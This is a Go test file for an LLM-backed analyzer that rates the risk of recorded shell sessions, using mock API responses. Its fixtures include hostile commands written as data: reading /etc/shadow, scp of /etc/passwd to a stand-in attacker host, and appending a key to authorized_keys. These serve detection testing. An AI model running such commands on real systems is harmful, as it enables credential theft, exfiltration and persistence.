package analyzer

import (
	"context"
	"encoding/json"
	"net/http"
	"net/http/httptest"
	"strings"
	"testing"
)

func TestOpenAICompatibleClientAnalyze(t *testing.T) {
	var seenAuth string
	var seenBody seenChatRequest
	server := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		seenAuth = r.Header.Get("Authorization")
		if r.URL.Path != "/chat/completions" {
			t.Fatalf("path = %q", r.URL.Path)
		}
		if err := json.NewDecoder(r.Body).Decode(&seenBody); err != nil {
			t.Fatalf("Decode() error = %v", err)
		}
		w.Header().Set("Content-Type", "application/json")
		w.WriteHeader(http.StatusOK)
		writeChatCompletion(t, w, AnalysisResult{
			Summary:               "read files",
			RiskLevel:             RiskHigh,
			Confidence:            "high",
			SensitiveDataObserved: "possible",
			Narrative:             "The session read files that commonly contain credentials. That is high risk because exposed secrets can enable follow-on access.",
			NotableCommands: []NotableCommand{
				{Command: "cat /etc/shadow", CommandIndex: 1, Reason: "reads local password hashes"},
			},
			Categories:         []string{"credential_access"},
			AttackTechniques:   []string{"T1003"},
			RecommendedActions: []string{"review credential exposure"},
			Findings:           []Finding{},
		})
	}))
	defer server.Close()

	client := OpenAICompatibleClient{BaseURL: server.URL, APIKey: "secret"}
	result, err := client.Analyze(context.Background(), AnalysisRequest{
		SessionID:       "s1",
		Username:        "alice",
		Model:           "qwen/qwen3.6-flash",
		ReasoningEffort: "low",
		Commands:        []string{"cat /etc/shadow", "export API_KEY=already-redacted"},
		Truncated:       true,
		RuleFindings: []Finding{
			{
				RuleName:  "secret",
				Command:   "export TOKEN=already-redacted",
				RiskLevel: RiskHigh,
				Evidence:  "token=already-redacted",
			},
		},
	})
	if err != nil {
		t.Fatalf("Analyze() error = %v", err)
	}
	if result.RiskLevel != RiskHigh {
		t.Fatalf("RiskLevel = %q", result.RiskLevel)
	}
	if result.Narrative == "" || len(result.NotableCommands) != 1 || len(result.RecommendedActions) != 1 {
		t.Fatalf("operator fields = %#v", result)
	}
	if result.NotableCommands[0].CommandIndex != 1 {
		t.Fatalf("CommandIndex = %d", result.NotableCommands[0].CommandIndex)
	}
	if seenAuth != "Bearer secret" {
		t.Fatalf("Authorization = %q", seenAuth)
	}
	if seenBody.ReasoningEffort != "low" {
		t.Fatalf("ReasoningEffort = %q", seenBody.ReasoningEffort)
	}
	if seenBody.ResponseFormat.Type != "json_object" {
		t.Fatalf("ResponseFormat.Type = %q", seenBody.ResponseFormat.Type)
	}
	for _, want := range []string{
		"notable_commands",
		"recommended_actions",
		"Base conclusions ONLY",
		"oversized_input",
		"Do not invent hosts",
		"command_index",
		"single short headline sentence",
		"must not restate the summary verbatim",
		"must not simply repeat the narrative",
	} {
		if !strings.Contains(seenBody.Messages[0].Content, want) {
			t.Fatalf("system prompt missing %q: %s", want, seenBody.Messages[0].Content)
		}
	}
	payload := decodeSeenPrompt(t, seenBody)
	if len(payload.Commands) != 2 {
		t.Fatalf("Commands = %#v", payload.Commands)
	}
	if !payload.Truncated {
		t.Fatal("Truncated = false")
	}
	if len(payload.RuleFindings) != 1 {
		t.Fatalf("RuleFindings = %#v", payload.RuleFindings)
	}
	if payload.Commands[0].Index != 1 || payload.Commands[0].Command != "cat /etc/shadow" {
		t.Fatalf("Commands[0] = %#v", payload.Commands[0])
	}
	if payload.Commands[1].Index != 2 || payload.Commands[1].Command != "export API_KEY=already-redacted" {
		t.Fatalf("Commands[1] = %#v", payload.Commands[1])
	}
	if payload.RuleFindings[0].Command != "export TOKEN=already-redacted" || payload.RuleFindings[0].Evidence != "token=already-redacted" {
		t.Fatalf("RuleFindings[0] = %#v", payload.RuleFindings[0])
	}
	for _, want := range []string{"commands.jsonl", "command_index", "truncated at the analysis cap", "oversized_input", "do not inflate risk"} {
		if !strings.Contains(payload.Instructions, want) {
			t.Fatalf("instructions missing %q: %s", want, payload.Instructions)
		}
	}
}

func TestOpenAICompatibleClientAnalyzeIncludesSessionSummaries(t *testing.T) {
	var seenBody seenChatRequest
	server := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if err := json.NewDecoder(r.Body).Decode(&seenBody); err != nil {
			t.Fatalf("Decode() error = %v", err)
		}
		w.Header().Set("Content-Type", "application/json")
		w.WriteHeader(http.StatusOK)
		_, _ = w.Write([]byte(`{"choices":[{"message":{"role":"assistant","content":"{\"summary\":\"clustered activity\",\"risk_level\":\"medium\",\"confidence\":\"medium\",\"sensitive_data_observed\":\"none\",\"findings\":[]}"}}]}`))
	}))
	defer server.Close()

	client := OpenAICompatibleClient{BaseURL: server.URL}
	_, err := client.Analyze(context.Background(), AnalysisRequest{
		SessionID:       "s2",
		Username:        "alice",
		Scope:           "requester_investigation",
		Model:           "openai/gpt-5.5-20260423",
		ReasoningEffort: "high",
		SessionSummaries: []Summary{
			{
				SessionID:   "s1",
				Username:    "alice",
				StartedAt:   "2026-06-28T17:00:00Z",
				RiskLevel:   RiskLow,
				SummaryJSON: `{"summary":"listed files"}`,
				FactsJSON:   `{"commands":["ls"]}`,
			},
		},
	})
	if err != nil {
		t.Fatalf("Analyze() error = %v", err)
	}
	if len(seenBody.Messages) != 2 {
		t.Fatalf("messages = %#v", seenBody.Messages)
	}
	if seenBody.ReasoningEffort != "high" {
		t.Fatalf("ReasoningEffort = %q", seenBody.ReasoningEffort)
	}
	payload := decodeSeenPrompt(t, seenBody)
	if payload.Scope != ScopeRequesterInvestigation {
		t.Fatalf("Scope = %q", payload.Scope)
	}
	if len(payload.SessionSummaries) != 1 {
		t.Fatalf("SessionSummaries = %#v", payload.SessionSummaries)
	}
	summary := payload.SessionSummaries[0]
	if summary.SessionID != "s1" || !strings.Contains(summary.SummaryJSON, "listed files") || !strings.Contains(summary.FactsJSON, `"ls"`) {
		t.Fatalf("SessionSummaries[0] = %#v", summary)
	}
}

func TestOpenAICompatibleClientAnalyzeRejectsInvalidRisk(t *testing.T) {
	server := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Content-Type", "application/json")
		w.WriteHeader(http.StatusOK)
		_, _ = w.Write([]byte(`{"choices":[{"message":{"role":"assistant","content":"{\"summary\":\"bad\",\"risk_level\":\"spicy\",\"confidence\":\"high\",\"sensitive_data_observed\":\"none\",\"findings\":[]}"}}]}`))
	}))
	defer server.Close()

	client := OpenAICompatibleClient{BaseURL: server.URL}
	_, err := client.Analyze(context.Background(), AnalysisRequest{
		SessionID: "s1",
		Username:  "alice",
		Model:     "qwen/qwen3.6-flash",
	})
	if err == nil {
		t.Fatal("Analyze() error = nil")
	}
	if !strings.Contains(err.Error(), "risk_level") {
		t.Fatalf("Analyze() error = %v", err)
	}
}

func TestOpenAICompatibleClientAnalyzeNormalizesSensitiveDataObserved(t *testing.T) {
	tests := []struct {
		name    string
		content string
		want    string
	}{
		{
			name:    "boolean false",
			content: `{"summary":"ok","risk_level":"low","confidence":"high","sensitive_data_observed":false,"findings":[]}`,
			want:    "none",
		},
		{
			name:    "array of strings",
			content: `{"summary":"keys read","risk_level":"high","confidence":"high","sensitive_data_observed":["~/.ssh/id_rsa","/etc/passwd"],"findings":[]}`,
			want:    "~/.ssh/id_rsa, /etc/passwd",
		},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			result, err := decodeAnalysisResult(tt.content)
			if err != nil {
				t.Fatalf("decodeAnalysisResult() error = %v", err)
			}
			if result.SensitiveDataObserved != tt.want {
				t.Fatalf("SensitiveDataObserved = %q, want %q", result.SensitiveDataObserved, tt.want)
			}
		})
	}
}

func TestOpenAICompatibleClientAnalyzeNormalizesFindingStringLists(t *testing.T) {
	result, err := decodeAnalysisResult(`{
		"summary":"exfiltration",
		"risk_level":"high",
		"confidence":"high",
		"sensitive_data_observed":"possible",
		"findings":[{
			"rule_name":"data_exfiltration",
			"command":"scp /etc/passwd attacker@example.invalid:/tmp/passwd",
			"risk_level":"high",
			"categories":"exfiltration",
			"attack_techniques":"T1041",
			"evidence":"External transfer"
		}]
	}`)
	if err != nil {
		t.Fatalf("decodeAnalysisResult() error = %v", err)
	}
	if len(result.Findings) != 1 {
		t.Fatalf("Findings = %#v", result.Findings)
	}
	finding := result.Findings[0]
	if len(finding.Categories) != 1 || finding.Categories[0] != "exfiltration" {
		t.Fatalf("Categories = %#v", finding.Categories)
	}
	if len(finding.AttackTechniques) != 1 || finding.AttackTechniques[0] != "T1041" {
		t.Fatalf("AttackTechniques = %#v", finding.AttackTechniques)
	}
}

func TestOpenAICompatibleClientAnalyzeDecodesOperatorFields(t *testing.T) {
	result, err := decodeAnalysisResult(`{
		"summary":"authorized_keys changed",
		"risk_level":"medium",
		"confidence":"high",
		"sensitive_data_observed":"none",
		"narrative":"The session appended a key to authorized_keys. That can establish SSH persistence, so the operator should verify whether the key is expected.",
		"notable_commands":[{"command":"echo ssh-rsa AAAA... >> ~/.ssh/authorized_keys","reason":"changes SSH login trust"}],
		"categories":["persistence"],
		"attack_techniques":["T1098.004"],
		"recommended_actions":["review authorized_keys change"],
		"findings":[]
	}`)
	if err != nil {
		t.Fatalf("decodeAnalysisResult() error = %v", err)
	}
	if result.Narrative == "" {
		t.Fatal("Narrative = empty")
	}
	if len(result.NotableCommands) != 1 || result.NotableCommands[0].Reason != "changes SSH login trust" {
		t.Fatalf("NotableCommands = %#v", result.NotableCommands)
	}
	if result.NotableCommands[0].CommandIndex != 0 {
		t.Fatalf("CommandIndex = %d", result.NotableCommands[0].CommandIndex)
	}
	if len(result.Categories) != 1 || result.Categories[0] != "persistence" {
		t.Fatalf("Categories = %#v", result.Categories)
	}
	if len(result.AttackTechniques) != 1 || result.AttackTechniques[0] != "T1098.004" {
		t.Fatalf("AttackTechniques = %#v", result.AttackTechniques)
	}
	if len(result.RecommendedActions) != 1 || result.RecommendedActions[0] != "review authorized_keys change" {
		t.Fatalf("RecommendedActions = %#v", result.RecommendedActions)
	}
}

func TestOpenAICompatibleClientAnalyzeDecodesNotableCommandIndexes(t *testing.T) {
	result, err := decodeAnalysisResult(`{
		"summary":"indexed commands",
		"risk_level":"medium",
		"confidence":"high",
		"sensitive_data_observed":"none",
		"notable_commands":[
			{"command":"cat /etc/shadow","command_index":1,"reason":"reads password hashes"},
			{"command":"id","command_index":"2","reason":"checks privileges"},
			{"command":"whoami","reason":"old summary format"},
			{"command":"uptime","command_index":{},"reason":"bad index should not break decode"}
		],
		"findings":[]
	}`)
	if err != nil {
		t.Fatalf("decodeAnalysisResult() error = %v", err)
	}
	if len(result.NotableCommands) != 4 {
		t.Fatalf("NotableCommands = %#v", result.NotableCommands)
	}
	wantIndexes := []int{1, 2, 0, 0}
	for i, want := range wantIndexes {
		if result.NotableCommands[i].CommandIndex != want {
			t.Fatalf("NotableCommands[%d].CommandIndex = %d, want %d", i, result.NotableCommands[i].CommandIndex, want)
		}
	}
}

func TestOpenAICompatibleClientAnalyzeDecodesNotableCommandStrings(t *testing.T) {
	result, err := decodeAnalysisResult(`{
		"summary":"commands noted",
		"risk_level":"low",
		"confidence":"high",
		"sensitive_data_observed":"none",
		"notable_commands":["whoami","id"],
		"findings":[]
	}`)
	if err != nil {
		t.Fatalf("decodeAnalysisResult() error = %v", err)
	}
	if len(result.NotableCommands) != 2 {
		t.Fatalf("NotableCommands = %#v", result.NotableCommands)
	}
	if result.NotableCommands[0] != (NotableCommand{Command: "whoami"}) || result.NotableCommands[1] != (NotableCommand{Command: "id"}) {
		t.Fatalf("NotableCommands = %#v", result.NotableCommands)
	}
}

func TestOpenAICompatibleClientAnalyzeDecodesOldSummaries(t *testing.T) {
	result, err := decodeAnalysisResult(`{
		"summary":"listed files",
		"risk_level":"none",
		"confidence":"high",
		"sensitive_data_observed":"none",
		"findings":[]
	}`)
	if err != nil {
		t.Fatalf("decodeAnalysisResult() error = %v", err)
	}
	if result.Summary != "listed files" || result.RiskLevel != RiskNone {
		t.Fatalf("result = %#v", result)
	}
	if len(result.NotableCommands) != 0 || len(result.Categories) != 0 || len(result.RecommendedActions) != 0 {
		t.Fatalf("new fields = %#v", result)
	}
}

type seenChatRequest struct {
	ResponseFormat struct {
		Type string `json:"type"`
	} `json:"response_format"`
	Model           string `json:"model"`
	ReasoningEffort string `json:"reasoning_effort"`
	Messages        []struct {
		Role    string `json:"role"`
		Content string `json:"content"`
	} `json:"messages"`
}

type seenPromptPayload struct {
	SessionID            string              `json:"session_id"`
	Username             string              `json:"username"`
	PublicKeyFingerprint string              `json:"public_key_fingerprint,omitempty"`
	Scope                string              `json:"scope,omitempty"`
	Instructions         string              `json:"instructions"`
	Commands             []seenPromptCommand `json:"commands"`
	RuleFindings         []Finding           `json:"rule_findings"`
	SessionSummaries     []Summary           `json:"session_summaries,omitempty"`
	Truncated            bool                `json:"truncated,omitempty"`
}

type seenPromptCommand struct {
	Index   int    `json:"index"`
	Command string `json:"command"`
}

func decodeSeenPrompt(t *testing.T, request seenChatRequest) seenPromptPayload {
	t.Helper()
	if len(request.Messages) != 2 {
		t.Fatalf("messages = %#v", request.Messages)
	}
	var payload seenPromptPayload
	if err := json.Unmarshal([]byte(request.Messages[1].Content), &payload); err != nil {
		t.Fatalf("user prompt payload is not JSON: %v", err)
	}
	return payload
}

func writeChatCompletion(t *testing.T, w http.ResponseWriter, result AnalysisResult) {
	t.Helper()
	content, err := json.Marshal(result)
	if err != nil {
		t.Fatalf("Marshal(result) error = %v", err)
	}
	if err := json.NewEncoder(w).Encode(chatCompletionResponse{
		Choices: []chatCompletionChoice{
			{Message: chatMessage{Role: "assistant", Content: string(content)}},
		},
	}); err != nil {
		t.Fatalf("Encode(chat completion) error = %v", err)
	}
}
